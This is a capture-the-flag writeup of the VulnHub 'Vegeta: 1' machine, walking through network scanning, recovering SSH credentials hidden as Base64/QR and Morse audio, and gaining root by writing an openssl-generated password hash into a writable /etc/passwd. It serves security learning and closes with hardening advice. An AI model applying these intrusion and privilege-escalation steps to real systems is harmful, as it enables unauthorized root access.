# VulnHub — Vegeta: 1 | Boot-to-Root Writeup

**Author:** Greg Ochieng ([@PrimeNexuss](https://github.com/PrimeNexuss))  
**Organization:** [Nex-Experience](https://github.com/PrimeNexuss)  
**Date:** March 2026  
**Difficulty:** Beginner / Intermediate  
**OS:** Linux — Debian 10 (Buster)

---

## Target Info

| Field | Details |
|---|---|
| Machine | Vegeta: 1 |
| VulnHub Link | https://www.vulnhub.com/entry/vegeta-1,501/ |
| Target IP | 192.168.56.130 |
| Attacker | Kali Linux (VirtualBox Host-Only) |
| Open Ports | 22/tcp (OpenSSH 7.9p1), 80/tcp (Apache 2.4.38) |
| Goal | Root shell + read /root/root.txt |

---

## Attack Summary

This was a fully manual boot-to-root requiring multi-stage credential decoding before any shell access was possible. No brute-force or exploit frameworks were used.

```
netdiscover → nmap → web recon → robots.txt → /find_me → Base64 decode
→ QR code → password hint → /bulma/hahahaha.wav → Morse decode → SSH creds
→ ssh trunks@target → writable /etc/passwd → openssl hash → su root → FLAG
```

---

## Step-by-Step Walkthrough

### 1. Host Discovery

```bash
sudo netdiscover -r 192.168.56.0/24
```

Target identified at `192.168.56.130` (MAC: 08:00:27:51:00:A5 — VirtualBox NIC).

---

### 2. Port & Service Scan

```bash
sudo nmap -Pn -sV -sC -T5 -p- 192.168.56.130
```

**Results:**

```
22/tcp  open  ssh   OpenSSH 7.9p1 Debian 10+deb10u2
80/tcp  open  http  Apache httpd 2.4.38 (Debian)
```

---

### 3. Web Enumeration

**Landing page** (`http://192.168.56.130/`) → Dragon Ball Z-themed "King Vegeta" page. No actionable content.

**robots.txt** (`http://192.168.56.130/robots.txt`):

```
*
/find_me
```

Hidden directory disclosed.

---

### 4. /find_me — Base64 → QR Code

`/find_me/` had directory listing enabled. Inside: `find_me.html`.

The rendered page showed only `Vegeta-1.0` — but **view-source** revealed a massive Base64-encoded blob in an HTML comment at line 276.

**Decoded using CyberChef:**

```
Recipe: From Base64 (A-Za-z0-9+/=) → Convert Image Format (JPEG)
Output: QR code image
```

**QR code scanned at qrscanner.org:**

```
Password : topshellv
```

Password recovered. Username still unknown — continue enumerating.

---

### 5. /bulma — Morse Code Audio

`http://192.168.56.130/bulma/` (dir listing enabled) contained `hahahaha.wav` (231K).

Downloaded and uploaded to **morsecode.world** → Audio Decoder (Adaptive):

```
USER : TRUNKS  PASSWORD : US3R(S IN DOLLARS SYMBOL)
```

Interpret hint → replace `S` with `$`:

```
Username: trunks
Password: u$3r
```

---

### 6. Initial Access — SSH

```bash
ssh trunks@192.168.56.130
# Password: u$3r
```

Shell obtained as `trunks` on host `Vegeta` (Debian 10).

---

### 7. Privilege Escalation — Writable /etc/passwd

```bash
ls -al /etc/passwd
# -rw-r--r-- 1 trunks root 1486 Jun 28  2020 /etc/passwd
```

`trunks` **owns** `/etc/passwd` → direct write access. Critical misconfiguration.

**Generate MD5 crypt hash:**

```bash
openssl passwd -1 rootme123
# $1$IjeukqJM$B97XM/OYotpPgs6JuCLuB0
```

**Edit /etc/passwd — modify root entry:**

```bash
nano /etc/passwd
```

Change:
```
root:x:0:0:root:/root:/bin/bash
```

To:
```
root:$1$IjeukqJM$B97XM/OYotpPgs6JuCLuB0:0:0:root:/root:/bin/bash
```

**Switch to root:**

```bash
su - root
# Password: rootme123
root@Vegeta:~#
```

---

### 8. Root Flag

```bash
cat /root/root.txt
```

```
                    VEGITA  [ASCII art]

Hurray you got root
Share your screenshot in telegram : https://t.me/joinchat/MnPu-h3Jg4CrUSCXJpegNw
```

---

## Vulnerabilities Found

| # | Vulnerability | Severity | CVSS |
|---|---|---|---|
| 1 | Writable `/etc/passwd` (trunks owns the file) | **Critical** | 9.8 |
| 2 | Credential exposure via Base64/QR/Morse on HTTP | **High** | 7.5 |
| 3 | Sensitive files in public web directories | **High** | 7.1 |
| 4 | Apache directory listing enabled | **Medium** | 5.3 |

---

## MITRE ATT&CK Mapping

| Tactic | Technique | ID |
|---|---|---|
| Reconnaissance | Network Service Scanning | T1046 |
| Discovery | File and Directory Discovery | T1083 |
| Collection | Data from Web-Accessible Resources | T1005 |
| Credential Access | Credentials in Files (encoded) | T1552.001 |
| Initial Access | Valid Accounts: Local Accounts | T1078.003 |
| Privilege Escalation | File Permission Misconfiguration | T1548 |
| Credential Access | OS Credential Dumping: /etc/passwd | T1003.008 |
| Persistence | Account Manipulation | T1098 |

---

## Tools Used

| Tool | Purpose |
|---|---|
| `netdiscover` | ARP host discovery |
| `nmap` | Port/service/version scan |
| Browser | Web enumeration, source inspection |
| CyberChef | Base64 decode + image conversion |
| qrscanner.org | QR code decode |
| morsecode.world | Morse audio decode |
| `ssh` | Initial shell access |
| `openssl passwd -1` | MD5 crypt hash generation |
| `nano` | /etc/passwd modification |
| `su` | Root escalation |

---

## Key Takeaways

- **Obscurity ≠ Security** — Base64, QR codes, and Morse code are encoding, not encryption. Trivially reversible.
- **File permission audits matter** — A writable `/etc/passwd` is an instant root takeover. One command.
- **Directory listing = information disclosure** — Always disable `Options Indexes` on production Apache.
- **robots.txt discloses, it doesn't hide** — Disallowed paths are a roadmap for attackers.

---

## Full Report

The complete professional vulnerability assessment report (DOCX) is included in this repository:  
📄 `Vegeta1_Writeup_Primenexuss.docx`

---

*Writeup by Greg Ochieng (Primenexuss) | [Nex-Experience](https://github.com/PrimeNexuss) | For educational purposes only — tested in isolated lab environment.*

---

## References

| # | Reference | URL |
|---|---|---|
| 1 | Vegeta: 1 — VulnHub | https://www.vulnhub.com/entry/vegeta-1,501/ |
| 2 | Nmap — Network Mapper | https://nmap.org/ |
| 3 | netdiscover — ARP Scanner | https://github.com/netdiscover-scanner/netdiscover |
| 4 | Apache — Options Directive | https://httpd.apache.org/docs/2.4/mod/core.html#options |
| 5 | CyberChef — GCHQ | https://gchq.github.io/CyberChef/ |
| 6 | QRscanner.org | https://www.qrscanner.org/scan-qr-code-from-image |
| 7 | morsecode.world — Audio Decoder | https://morsecode.world/international/decoder/audio-decoder-adaptive.html |
| 8 | GTFOBins — openssl | https://gtfobins.github.io/gtfobins/openssl/ |
| 9 | openssl-passwd(1) Manual | https://www.openssl.org/docs/man1.1.1/man1/openssl-passwd.html |
| 10 | passwd(5) — Linux Manual | https://man7.org/linux/man-pages/man5/passwd.5.html |
| 11 | HackTricks — Writable /etc/passwd | https://book.hacktricks.xyz/linux-hardening/privilege-escalation#writable-etc-passwd |
| 12 | MITRE ATT&CK T1046 | https://attack.mitre.org/techniques/T1046/ |
| 13 | MITRE ATT&CK T1083 | https://attack.mitre.org/techniques/T1083/ |
| 14 | MITRE ATT&CK T1552.001 | https://attack.mitre.org/techniques/T1552/001/ |
| 15 | MITRE ATT&CK T1078.003 | https://attack.mitre.org/techniques/T1078/003/ |
| 16 | MITRE ATT&CK T1548 | https://attack.mitre.org/techniques/T1548/ |
| 17 | MITRE ATT&CK T1003.008 | https://attack.mitre.org/techniques/T1003/008/ |
| 18 | CVSS v3.1 Specification — FIRST | https://www.first.org/cvss/specification-document |
| 19 | OWASP Testing Guide v4.2 | https://owasp.org/www-project-web-security-testing-guide/ |
| 20 | PrimeNexuss — GitHub Portfolio | https://github.com/PrimeNexuss |
